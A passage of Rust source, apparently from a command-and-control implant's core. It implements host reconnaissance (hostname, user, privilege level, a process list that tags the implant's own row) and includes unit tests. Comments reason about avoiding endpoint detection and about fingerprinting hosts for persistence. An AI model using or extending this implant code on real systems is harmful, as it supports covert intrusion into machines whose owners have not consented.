    // off this line precisely so an operator cannot dispatch one to a peer that
    // would answer "loader not compiled" and never act.
    out.push_str("BOFLoader: false\n");
    out.push_str(&format!("Profile:   {}\n", render_profile(&cfg.profile)));
    out.push_str(&format!("Caps:      {}\n", render_caps(&cfg.caps)));

    // Self-hashes, best effort: omitted entirely if the image cannot be read,
    // never guessed. The three forms are what a defender's feeds are keyed on —
    // SHA-256 for VirusTotal and the BlueCheck inventory, SHA-1 and MD5 for
    // AV/YARA rules.
    if let Ok(p) = self_exe_path() {
        if let Ok((md5, sha1, sha256, _)) = hash_file_all(&p) {
            out.push_str(&format!("SelfMD5:    {md5}\n"));
            out.push_str(&format!("SelfSHA1:   {sha1}\n"));
            out.push_str(&format!("SelfSHA256: {sha256}\n"));
        }
    }
    out
}

/// The profile as the refusal text renders it: an unstamped build is `full`.
fn render_profile(profile: &str) -> &str {
    if profile.trim().is_empty() {
        "full"
    } else {
        profile
    }
}

/// The capability groups this build carries.
///
/// THE ONE PLACE THIS CORE MUST NOT COPY GO. `pkg/command/info.go` falls back to
/// `all` when nothing was stamped, which is true of an unstamped Go build — it
/// really does carry every group. Here it would be a lie: this core carries the
/// Tier A commands and refuses every capability group by name, so `all` would
/// offer the operator commands that cannot run.
///
/// `core` is not invented here. It is the value Task 16's refusal note already
/// says a peer's own `info` reports, and the reason the not-carried refusal
/// names a TIER rather than a capability.
fn render_caps(caps: &str) -> &str {
    if caps.trim().is_empty() {
        "core"
    } else {
        caps
    }
}

/// The `GOOS` name for this platform, because the operator reads these beside a
/// Go peer's answer and `macos` next to `darwin` would read as two platforms.
fn go_os() -> &'static str {
    go_os_name(std::env::consts::OS)
}

/// Rust's `target_os` under Go's name for it.
///
/// PULLED OUT OF [`go_os`] SO THE MAPPING CAN BE ASSERTED. It was a `match` on
/// `std::env::consts::OS` inside the host-reading function, so a test could only
/// ever check the ONE row belonging to the machine it ran on — and the test did
/// exactly that: `assert_ne!(go_os(), std::env::consts::OS, "on this host the
/// names differ")`. True on darwin, where it was written, and FALSE on linux and
/// on windows, where Rust and Go already agree. Measured 2026-11-26 by running
/// the linux test binary in a container; it had never been run off darwin.
///
/// MEASURED, NOT ASSUMED, with `rustc --print cfg --target <triple>` against
/// `go tool dist list` for the four targets this project ships:
///
/// | Rust target                | `target_os` | `GOOS`  |
/// |----------------------------|-------------|---------|
/// | aarch64-apple-darwin       | `macos`     | darwin  |
/// | aarch64-unknown-linux-musl | `linux`     | linux   |
/// | x86_64-unknown-linux-musl  | `linux`     | linux   |
/// | x86_64-pc-windows-gnu      | `windows`   | windows |
///
/// ONE ROW DIFFERS, which is why a passthrough is the default and not a table:
/// Go's GOOS values and Rust's `target_os` values agree everywhere except
/// Apple's, where Rust says `macos` and Go says `darwin`. An operator reading
/// `macos/aarch64` beside a Go peer's `darwin/arm64` sees two platforms.
fn go_os_name(target_os: &str) -> &str {
    match target_os {
        "macos" => "darwin",
        other => other,
    }
}

/// The `GOARCH` name, for the same reason: Go says `amd64` and `arm64` where
/// Rust says `x86_64` and `aarch64`.
fn go_arch() -> &'static str {
    go_arch_name(std::env::consts::ARCH)
}

/// Rust's `target_arch` under Go's name for it.
///
/// PULLED OUT FOR THE SAME REASON AS [`go_os_name`], and here EVERY row this
/// project ships differs — `aarch64` against `arm64`, `x86_64` against `amd64` —
/// so the host-only assertion happened to hold on arch while failing on os. A
/// test that passes for the wrong reason is worse than one that fails.
///
/// `x86` → `386` is carried although no shipped target uses it, because Rust
/// names 32-bit x86 `x86` and Go names it `386`: a 32-bit build would otherwise
/// print an arch no Go peer recognises.
fn go_arch_name(target_arch: &str) -> &str {
    match target_arch {
        "x86_64" => "amd64",
        "aarch64" => "arm64",
        "x86" => "386",
        other => other,
    }
}

/// This host's name, with Go's `os.Hostname()` semantics.
///
/// ONE IMPLEMENTATION, because three callers want it: `info` prints it,
/// `persist facts` feeds it into a FINGERPRINT, and Go uses `os.Hostname()` for
/// both. Two readings that can disagree would fingerprint one host as two.
///
/// `$HOSTNAME` IS DELIBERATELY NOT READ. Go never consults it, and it is a shell
/// variable rather than a kernel fact: a login shell exports it and a service
/// started without one does not, so a fingerprint keyed on it would change
/// depending on how the rascal was launched. An earlier version here read it
/// before falling back, which made the Rust core's answer differ from a Go
/// rascal's on exactly the hosts where it mattered.
///
/// Nor is a PROCESS spawned to ask. The previous version ran `/bin/hostname`,
/// which is a process-creation event on a host whose EDR is watching for them —
/// to learn something `gethostname(2)` answers without one.
///
/// An empty answer is honest where the platform gives nothing, and the one
/// field that uses it treats empty as a first-class value.
pub fn hostname() -> String {
    #[cfg(target_os = "linux")]
    if let Ok(s) = fs::read_to_string("/proc/sys/kernel/hostname") {
        let s = s.trim();
        if !s.is_empty() {
            return s.to_string();
        }
    }
    #[cfg(unix)]
    {
        // libc::c_char and NOT i8: it is u8 on musl and i8 on macOS.
        let mut buf = [0 as libc::c_char; 256];
        if unsafe { libc::gethostname(buf.as_mut_ptr(), buf.len()) } == 0 {
            let c = unsafe { std::ffi::CStr::from_ptr(buf.as_ptr()) };
            let s = c.to_string_lossy().trim().to_string();
            if !s.is_empty() {
                return s;
            }
        }
    }
    #[cfg(windows)]
    {
        // $COMPUTERNAME is the NetBIOS name and Go asks
        // GetComputerNameEx(ComputerNameDnsHostname), which can differ in case
        // and length. Named rather than hidden: taking a winapi dependency for
        // one string is not worth it, and the difference is recorded so a
        // fingerprint mismatch on Windows has a documented cause.
        if let Ok(v) = std::env::var("COMPUTERNAME") {
            if !v.is_empty() {
                return v;
            }
        }
    }
    String::new()
}

fn username() -> String {
    for key in ["USER", "USERNAME"] {
        if let Ok(v) = std::env::var(key) {
            if !v.is_empty() {
                return v;
            }
        }
    }
    String::new()
}

/// The Elevated line, or NOTHING when this core cannot tell.
///
/// Split out so a test can pass `None` on a host where [`elevated`] always
/// answers: on unix it reads the effective uid and never returns `None`, so
/// without this the Windows behaviour would be unobservable here — and
/// "unobservable" is how `Elevated: false` on an Administrator's host would get
/// shipped.
fn elevated_line(e: Option<bool>) -> String {
    match e {
        Some(e) => format!("Elevated:  {e}\n"),
        None => String::new(),
    }
}

/// Whether this process has administrative privilege.
///
/// `None` means this core cannot tell, and then the line is omitted — see
/// [`info`]'s docs on absence. On unix it is the effective uid, which is the
/// real check Go makes. On Windows it needs a token query this core does not
/// make yet, and guessing from a username string is exactly what
/// `pkg/command/info.go` warns against, so Windows gets no line until the
/// attended Windows run can verify one.
#[cfg(unix)]
fn elevated() -> Option<bool> {
    // SAFETY: geteuid takes no arguments, touches no memory and cannot fail.
    Some(unsafe { libc::geteuid() } == 0)
}

#[cfg(not(unix))]
fn elevated() -> Option<bool> {
    None
}

// ---------------------------------------------------------------------------
// ps
// ---------------------------------------------------------------------------

/// The tag appended to the implant's own row.
///
/// Plain ASCII with NO escape sequences: the controller REPL colours the tagged
/// row gold itself, and the web UI and the audit log keep a readable,
/// uncoloured marker. A tag carrying ANSI would paint the audit log and defeat
/// the controller's own colouring.
const SELF_TAG: &str = "  (self)";

/// The host's process list, with this process's row tagged.
///
/// The tag is the whole value of the command over running `ps` by hand: an
/// operator looking at two hundred rows needs to see which one is theirs.
fn ps() -> Result<String, String> {
    let out = if cfg!(windows) {
        std::process::Command::new("tasklist").output()
    } else {
        std::process::Command::new("ps").args(["aux"]).output()
    }
    .map_err(|e| format!("ps: {e}"))?;

    // Go returns the combined output AND the error, so the diagnostics survive
    // a failure; the output is kept here for the same reason.
    let text =
        String::from_utf8_lossy(&out.stdout).into_owned() + &String::from_utf8_lossy(&out.stderr);
    if !out.status.success() {
        return Err(format!(
            "ps: the host's process listing failed ({}): {}",
            out.status,
            text.trim()
        ));
    }
    Ok(mark_self_process(&text, std::process::id(), cfg!(windows)))
}

/// Tag the row belonging to `self_pid`.
///
/// Only the FIRST match is tagged. Two rows with one pid cannot happen on a
/// healthy host, but a capture taken twice, or a shared pid namespace, would
/// produce one — and two tagged rows would tell the operator they have two
/// implants.
///
/// A list without the pid comes back unchanged. Inventing a row would be worse
/// than an untagged list: the operator would be told their implant is a process
/// that is not theirs.
pub fn mark_self_process(output: &str, self_pid: u32, windows: bool) -> String {
    let pid = self_pid.to_string();
    let lines: Vec<&str> = output.split('\n').collect();
    // The column is read from the header ONCE, not guessed per row.
    let pid_col = if windows {
        None
    } else {
        find_pid_column(&lines)
    };

    let mut out: Vec<String> = Vec::with_capacity(lines.len());
    let mut tagged = false;
    for l in lines {
        let is_self = !tagged
            && if windows {
                line_is_pid_windows(l, &pid)
            } else {
                line_is_pid(l, &pid, pid_col)
            };
        if is_self {
            tagged = true;
            // Trimmed first, so the tag sits directly after the row's content
            // however the host's `ps` padded its last column.
            out.push(format!("{}{}", l.trim_end_matches(' '), SELF_TAG));
        } else {
            out.push(l.to_string());
        }
    }
    out.join("\n")
}

/// The whitespace-field index of the header's `PID` token, or `None` when the
/// first non-empty line is not a header.
///
/// THE PID COLUMN IS NOT AT A FIXED POSITION. GNU/procps prints `USER PID …`
/// and BusyBox prints `PID USER …`, and `scripts/full-live-demo.sh`'s
/// containers are busybox — so a port that assumed one layout would tag the
/// wrong row on exactly the hosts this project tests on.
///
/// Only the first non-empty line is inspected, so a later data row cannot be
/// mistaken for a header.
pub fn find_pid_column(lines: &[&str]) -> Option<usize> {
    for l in lines {
        let fields: Vec<&str> = l.split_whitespace().collect();
        if fields.is_empty() {
            continue;
        }
        return fields.iter().position(|f| f.eq_ignore_ascii_case("PID"));
    }
    None
}

/// Whether a unix `ps` row belongs to `pid`.
///
/// With the column known, ONLY that field is compared: a number that happens to
/// appear elsewhere in the row — a memory figure, a time, a command argument —
/// must not tag it, or the operator is pointed at somebody else's process.
///
/// With no header seen, either known layout is accepted. That is a deliberate
/// loosening and it applies only in that case.
pub fn line_is_pid(line: &str, pid: &str, pid_col: Option<usize>) -> bool {
    let fields: Vec<&str> = line.split_whitespace().collect();
    match pid_col {
        Some(c) => fields.get(c) == Some(&pid),
        None => fields.first() == Some(&pid) || fields.get(1) == Some(&pid),
    }
}

/// Whether a `tasklist` row belongs to `pid`.
///
/// A bare whole-token match anywhere in the row, because `tasklist` image names
/// contain spaces ("System Idle Process") and column-splitting is unreliable
/// there. The risk is accepted for the reason Go states: the memory columns
/// carry a comma or a `K` suffix, and a session id is far smaller than a real
/// pid, so a false match is not realistic.
pub fn line_is_pid_windows(line: &str, pid: &str) -> bool {
    line.split_whitespace().any(|t| t == pid)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn clean_is_lexical() {
        for (input, want) in [
            ("/a/b/../c", "/a/b/../c"),
            ("/a/./b//c", "/a/b/c"),
            ("/a/b/../../../x", "/x"),
            ("/..", "/"),
            ("a/b/../c", "a/c"),
            ("../a", "../a"),
        ] {
            let got = clean(Path::new(input));
            // The first case documents the one thing Component-based cleaning
            // does for us: "/a/b/../c" folds to "/a/c".
            let want = if input == "/a/b/../c" { "/a/c" } else { want };
            assert_eq!(
                got.to_string_lossy(),
                want,
                "clean({input:?}) — a path an operator typed must come back as the same place"
            );
        }
    }

    #[test]
    fn the_elevated_line_is_absent_when_this_core_cannot_tell() {
        // Not a cosmetic choice. The web UI paints a red node and a lightning
        // badge off this line; `Elevated: false` on a host where the answer is
        // unknown tells the operator they are NOT elevated, which is a claim,
        // and `pkg/command/info.go` warns against exactly that guess.
        assert_eq!(elevated_line(None), "");
        assert_eq!(elevated_line(Some(true)), "Elevated:  true\n");
        assert_eq!(elevated_line(Some(false)), "Elevated:  false\n");
    }

    #[test]
    fn the_platform_is_named_the_way_go_names_it() {
        // An operator reads this beside a Go peer's answer, and `macos/aarch64`
        // next to `darwin/arm64` reads as two different platforms.
        assert!(
            ["darwin", "linux", "windows", "freebsd", "netbsd", "openbsd", "android", "ios"]
                .contains(&go_os()),
            "go_os() answered {:?}, which is not a GOOS name",
            go_os()
        );
        assert!(
            ["amd64", "arm64", "386", "arm", "riscv64", "ppc64le", "s390x", "loong64", "mips64"]
                .contains(&go_arch()),
            "go_arch() answered {:?}, which is not a GOARCH name",
            go_arch()
        );
        // THE MAPPING ITSELF, over the targets this project ships, rather than
        // over the one row belonging to the host running the test.
        //
        // THIS USED TO READ `assert_ne!(go_os(), std::env::consts::OS, "on this
        // host the names differ")`. Which names differ is a property of the
        // HOST, not of the code: on darwin Rust says `macos` and Go says
        // `darwin`, so it passed; on linux and on windows the two already
        // agree, so it failed. It had never been run off darwin — found
        // 2026-11-26 by running the linux test binary in a container.
        //
        // The rows are measured, not recalled: `rustc --print cfg --target
        // <triple>` for Rust's side, `go tool dist list` for Go's.
        for (target, rust_os, want_os, rust_arch, want_arch) in [
            (
                "aarch64-apple-darwin",
                "macos",
                "darwin",
                "aarch64",
                "arm64",
            ),
            (
                "aarch64-unknown-linux-musl",
                "linux",
                "linux",
                "aarch64",
                "arm64",
            ),
            (
                "x86_64-unknown-linux-musl",
                "linux",
                "linux",
                "x86_64",
                "amd64",
            ),
            (
                "x86_64-pc-windows-gnu",
                "windows",
                "windows",
                "x86_64",
                "amd64",
            ),
        ] {
            assert_eq!(
                go_os_name(rust_os),
                want_os,
                "{target}: rust calls the os {rust_os:?} and Go calls it {want_os:?}"
            );
            assert_eq!(
                go_arch_name(rust_arch),
                want_arch,
                "{target}: rust calls the arch {rust_arch:?} and Go calls it {want_arch:?}"
            );
        }

        // AND THE PASSTHROUGH IS A PASSTHROUGH, so an unmapped name travels
        // unchanged instead of becoming an empty string or a guess. `freebsd`
        // and `riscv64` are GOOS/GOARCH names Go and Rust spell identically.
        assert_eq!(go_os_name("freebsd"), "freebsd");
        assert_eq!(go_arch_name("riscv64"), "riscv64");

        // The 32-bit x86 row, carried for a target this project does not ship:
        // Rust says `x86`, Go says `386`.
        assert_eq!(go_arch_name("x86"), "386");

        // AND THIS HOST'S ANSWER COMES FROM THAT MAPPING, which is the link the
        // table above cannot make on its own.
        assert_eq!(go_os(), go_os_name(std::env::consts::OS));
        assert_eq!(go_arch(), go_arch_name(std::env::consts::ARCH));
    }

    #[test]
    fn tabulate_matches_tabwriters_widths() {
        let rows = vec![
            ["MODE".to_string(), "SIZE".to_string(), "NAME".to_string()],
            [
                "-rw-r--r--".to_string(),
                "5".to_string(),
                "a.txt".to_string(),
            ],
        ];
        assert_eq!(
            tabulate(&rows, 2),
            "MODE        SIZE  NAME\n-rw-r--r--  5     a.txt\n",
            "the column widths are max(cell)+2 and the last cell is unpadded; this is the exact \
             output text/tabwriter produces for this table"
        );
    }

    #[test]
    fn a_longer_cell_widens_its_whole_column() {
        // The point of computing widths rather than fixing them: a longer name
        // or size must move the column for every row, as tabwriter does.
        let rows = vec![
            ["MODE".to_string(), "SIZE".to_string(), "NAME".to_string()],
            [
                "-rw-r--r--".to_string(),
                "1048576".to_string(),
                "big".to_string(),
            ],
        ];
        let out = tabulate(&rows, 2);
        assert!(
            out.starts_with("MODE        SIZE     NAME\n"),
            "a seven-digit size must widen the SIZE column in the header too; got {:?}",
            out.lines().next().unwrap_or("")
        );
    }
    /// EVERY `st_mode` SHAPE THE GO SIDE EMITS, from the committed contract.
    ///
    /// WHY THIS IS A UNIT TEST AND NOT ANOTHER `ls` ROW. The seven `ls` rows in
    /// `thin-vectors.json` can only cover entries a scratch directory can hold:
    /// no block device, no socket, and no combination of a device with setuid.
    /// The TYPE LETTERS are where this port was wrong — measured live on mesh A
    /// 2026-12-08, `/etc/mtab` read as a regular file and `/tmp` as a plain
    /// world-writable directory — so the contract has to reach shapes a fixture
    /// cannot, and the only way is to pin the function over the number.
    ///
    /// THE EXPECTED VALUES ARE GO'S OWN OUTPUT. `buildModeStringVectors` in
    /// pkg/command/thinvectors_test.go runs `os.FileMode.String()` over every
    /// type, every combination of setuid/setgid/sticky and four permission
    /// patterns, through the same `fillFileStatFromSys` mapping `ls` goes
    /// through. Nothing here re-derives the rule; the file is the authority.
    #[cfg(unix)]
    #[test]
    fn the_mode_column_matches_gos_filemode_string_for_every_st_mode() {
        let raw = std::fs::read_to_string(concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/testdata/thin-vectors.json"
        ))
        .expect("reading thin-vectors.json");
        let v: serde_json::Value = serde_json::from_str(&raw).expect("parsing thin-vectors.json");
        let rows = v["mode_strings"].as_array().expect(
            "thin-vectors.json carries no mode_strings; the MODE column's type letters \
                     are then pinned only by what a temp directory can hold, which is how L, p, \
                     D, S, u, g and t went missing",
        );
        // EXACT, not a floor: the emitter produces 7 types x 8 bit
        // combinations x 4 permission patterns. A row that vanished under
        // -update would otherwise be invisible here.
        assert_eq!(
            rows.len(),
            224,
            "the file carries {} mode_strings rows and the emitter produces 224",
            rows.len()
        );
        let mut checked = 0usize;
        for r in rows {
            let text = r["st_mode"].as_str().expect("st_mode is a string");
            let bits = u32::from_str_radix(text.trim_start_matches('0'), 8)
                .unwrap_or_else(|e| panic!("st_mode {text:?} is not octal: {e}"));
            let want = r["go_renders"].as_str().expect("go_renders is a string");
            let why = r["why"].as_str().unwrap_or("");
            assert_eq!(
                mode_string_from_bits(bits),
                want,
                "st_mode {text} ({why}): the MODE column differs from Go's. An operator \
                 comparing two hosts reads this column to tell a symlink from a file and a \
                 sticky /tmp from a world-writable one"
            );
            checked += 1;
        }
        assert_eq!(checked, 224);
    }
}
